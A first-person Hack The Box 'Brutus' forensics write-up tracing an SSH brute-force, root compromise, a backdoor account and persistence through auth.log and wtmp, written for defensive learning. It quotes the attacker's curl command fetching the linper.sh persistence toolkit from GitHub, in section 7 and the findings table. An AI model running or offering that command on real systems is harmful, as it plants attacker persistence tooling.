# HTB Sherlock : Brutus

## Overview

**Brutus** is a Hack The Box Sherlock (DFIR) investigation focused on analysing Linux authentication logs to identify a brute-force attack, confirm unauthorised access, and trace the attacker's activity after gaining access to a server.

The investigation involved examining `auth.log` and `wtmp` to reconstruct the attack timeline, identify the compromised account, and investigate persistence through the creation of a new privileged user.

## Investigation Objectives

- Identify the source IP address responsible for the brute-force activity.
- Determine which account was successfully compromised.
- Establish the attacker's interactive login time.
- Identify the SSH session associated with the attacker.
- Detect the creation of a new account for persistence.
- Identify the command used to download a persistence script.

## Tools and Artifacts

| Tool / Artifact | Purpose |
|---|---|
| `auth.log` | Analyse authentication attempts, successful logins, and account activity |
| `wtmp` | Review historical login and logout sessions |
| `last` | Extract login session information from `wtmp` |
| Linux command line | Inspect and analyse log files |
| MITRE ATT&CK | Map observed attacker techniques |

## Investigation Process

### 1. Analysing Authentication Logs

I began by examining `auth.log` to identify suspicious authentication activity.

The log contained repeated failed SSH login attempts originating from the same external IP address. This behaviour was consistent with a brute-force attack.

**Finding:**

- Attacker IP address: `65.2.161.68`
- Compromised account: `root`

The logs also showed that the attacker eventually authenticated successfully using the root account.

### 2. Identifying the Interactive Login Time

I examined the `wtmp` artifact to identify when the attacker manually logged in to the server.

The `last` command was used to inspect recorded login sessions and display full timestamps in UTC.

```bash
TZ=utc last -f wtmp -F
```

**Finding:**

- Attacker's interactive login: `2024-03-06 06:32:45 UTC`

This helped distinguish the interactive login time recorded in `wtmp` from the authentication activity recorded in `auth.log`.

### 3. Identifying the SSH Session

I correlated the attacker's successful root authentication with the corresponding SSH session information in `auth.log`.

**Finding:**

- SSH session ID: `37`

This session identifier helped associate the attacker's activity with the relevant login session.

### 4. Detecting Account Creation

Further analysis of `auth.log` revealed that the attacker created a new user account.

**Finding:**

- Newly created account: `cyberjunkie`

The account was created as part of the attacker's persistence activity and was granted elevated privileges.

Creating an additional account can allow an attacker to maintain access even after the original compromised session ends.

### 5. Mapping the Persistence Technique

The account creation activity was mapped to the MITRE ATT&CK framework.

**Technique:**

- **T1136.001 : Create Account: Local Account**

This technique describes an attacker creating a local account to maintain access to a compromised system.

### 6. Determining the First SSH Session End Time

I reviewed the authentication logs to identify when the attacker's initial root SSH session ended.

**Finding:**

- First SSH session ended: `2024-03-06 06:37:24 UTC`

This timestamp helped establish the sequence of activity before the attacker continued using the newly created account.

### 7. Identifying the Persistence Script Download

The logs showed that the attacker later accessed the server using the newly created account and used `sudo` to download a script.

**Command identified:**

```bash
/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

**File downloaded:** `linper.sh`

The script was identified as a persistence toolkit. Its download was an important indicator of the attacker's attempt to establish continued access.

## Key Findings

| Investigation Question | Finding |
|---|---|
| Attacker IP address | `65.2.161.68` |
| Compromised account | `root` |
| Interactive login time | `2024-03-06 06:32:45 UTC` |
| SSH session ID | `37` |
| Newly created account | `cyberjunkie` |
| Persistence technique | `T1136.001` |
| First root SSH session ended | `2024-03-06 06:37:24 UTC` |
| Downloaded script | `linper.sh` |
| Download command | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## MITRE ATT&CK Mapping

| Technique ID | Technique | Observed Activity |
|---|---|---|
| T1110.001 | Password Guessing | Repeated failed authentication attempts against SSH |
| T1021.004 | SSH | Remote access through SSH |
| T1136.001 | Create Account: Local Account | Creation of the `cyberjunkie` account |

## Security Recommendations

- Disable direct root SSH login where operationally possible.
- Use SSH key-based authentication instead of password authentication.
- Enforce strong passwords and multi-factor authentication where supported.
- Implement rate limiting or tools such as Fail2ban to reduce brute-force attempts.
- Monitor repeated failed authentication attempts and successful logins from unusual IP addresses.
- Alert on unexpected local account creation and privilege changes.
- Monitor suspicious use of `sudo`, especially commands that download scripts from external sources.
- Review persistence mechanisms and investigate unexpected scripts on compromised systems.

## Skills Demonstrated

- Linux log analysis
- SSH authentication investigation
- Brute-force attack detection
- `auth.log` analysis
- `wtmp` and `last` investigation
- Login session correlation
- Linux account creation detection
- Persistence investigation
- MITRE ATT&CK mapping
- Digital forensics and incident response

## Conclusion

I completed the Brutus investigation by analysing Linux authentication logs and login history artifacts.

The investigation identified a brute-force attack originating from `65.2.161.68`, successful access to the root account, and the creation of a new account named `cyberjunkie`. I also identified the attacker's SSH session details and the command used to download the `linper.sh` persistence script.

This investigation strengthened my understanding of Linux authentication logs, SSH session analysis, account-based persistence, and the importance of correlating multiple forensic artifacts during a security investigation.

---

**Platform:** Hack The Box  
**Challenge:** Sherlock : Brutus  
**Category:** Digital Forensics and Incident Response (DFIR)  
**Focus:** Linux Logs | SSH | Brute Force | Persistence

*This documentation is for educational and defensive cybersecurity purposes.*